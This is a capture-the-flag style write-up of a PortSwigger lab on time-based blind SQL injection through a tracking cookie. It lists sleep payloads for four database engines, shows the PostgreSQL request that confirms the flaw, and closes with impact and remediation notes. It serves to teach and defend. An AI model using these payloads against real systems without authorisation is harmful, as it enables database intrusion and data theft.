# Lab: Blind SQL injection with time delays
- **Lab Link:** [PortSwigger Academy](https://portswigger.net/web-security/sql-injection/blind/lab-time-delays)
- **Level:** Practitioner
- **Vulnerability:** SQL Injection (Blind / Time-based)
- **CWE:** [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- **OWASP:** A03:2021 – Injection

---

## Lab Description
This lab contains a blind SQL injection vulnerability. The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie. The results of the SQL query are not returned, and the application does not respond any differently based on whether the query returns any rows or causes an error. However, since the query is executed synchronously, it is possible to trigger conditional time delays to infer information. To solve this lab, we need to cause a 10 second delay.

---

> [!NOTE]
> **Cookie Header Encoding Note:**  
> Because some DBMS time-delay payloads rely on stacked queries using `;` (such as PostgreSQL `pg_sleep` or MSSQL `WAITFOR DELAY`), the semicolon must be URL-encoded as `%3b` inside the `Cookie` header so the server does not split `TrackingId` prematurely.

---

## 1. Analysis

- **Vulnerable Parameter:** `TrackingId` cookie (sent via `Cookie: TrackingId=...`)
- **Predicted Backend Query:**
  ```sql
  SELECT TrackingId FROM tracking WHERE TrackingId = '<COOKIE_VALUE>';
  ```
- **Detection Strategy (Unknown Backend DBMS):**
  - At the start of testing, we do not know which database engine runs behind the application.
  - Because query results are hidden, errors are suppressed, and the goal is simply to trigger a 10-second delay, we go straight to testing time-delay payloads across the major DBMS dialects (Oracle, Microsoft SQL Server, MySQL, and PostgreSQL) to identify the backend database and solve the lab at the same time.

---

## 2. Exploitation

### Step 1: Fingerprinting the backend DBMS with time-delay payloads
We test 10-second sleep payloads specific to each major database engine inside the `TrackingId` cookie and monitor the response time in Repeater.

| DBMS | Test Payload (`Cookie: TrackingId=...`) | Observed Response Time |
| :--- | :--- | :--- |
| **Oracle** | `xyz'+OR+1=dbms_pipe.receive_message(('a'),10)--+-` | `~200 ms` (no delay) |
| **Microsoft SQL Server** | `xyz'%3bWAITFOR+DELAY+'0:0:10'--+-` | `~200 ms` (no delay) |
| **MySQL** | `xyz'+OR+SLEEP(10)--+-` | `~200 ms` (no delay) |
| **PostgreSQL** | `xyz'%3bSELECT+pg_sleep(10)--+-` | `~10000 ms` (~10s delay) |

- **PostgreSQL Request (Triggering the 10-second delay):**
  ```http
  GET / HTTP/1.1
  Cookie: TrackingId=xyz'%3bSELECT+pg_sleep(10)--+-; session=...
  ```

  ![Step 1 - Oracle](images/step1_1.png)
  ![Step 1 - Microsoft SQL Server](images/step1_2.png)
  ![Step 1 - MySQL](images/step1_3.png)
  ![Step 1 - PostgreSQL](images/step1_4.png)

- **Result:** The Oracle, MSSQL, and MySQL payloads return `200 OK` immediately with normal latency. Only the PostgreSQL `pg_sleep(10)` payload pauses the server response for over 10 seconds before returning `200 OK`.  
  $\Rightarrow$ This confirms both that the backend database is **PostgreSQL** (supporting stacked queries with `;`) and that `TrackingId` is vulnerable to synchronous **Time-based Blind SQL Injection**.

---

### Step 2: Confirming the Lab is Solved
After sending the `pg_sleep(10)` payload and waiting for the 10-second response delay, refresh the lab page in the browser.
- **Result:** The lab banner updates to **Solved**.

![Step 2 - Lab Solved](images/step2.png)

---

## 3. Impact
- **Blind Vulnerability Confirmation:** Even when the application hides query output and suppresses database errors, an attacker can fingerprint the backend database and confirm arbitrary SQL execution by measuring response times.
- **Data Exfiltration & Resource Exhaustion:** Because the query runs synchronously, an attacker can escalate this flaw with conditional `CASE / WHEN` delays to extract sensitive data (such as user credentials) character by character, or trigger repeated sleep queries to exhaust database connections.

---

## 4. Remediation
- **Parameterized Queries (Prepared Statements):** Bind all user-controlled input, including HTTP cookies and headers, using query parameters instead of string concatenation.
- **Disable Stacked Queries & Restrict Input:** Avoid allowing multiple statements per query when not required, and validate the `TrackingId` cookie against an allowlist format (such as fixed-length alphanumeric characters) before passing it to the database.
- **Principle of Least Privilege:** Restrict the database account used by analytics features so it cannot access sensitive tables like `users`.
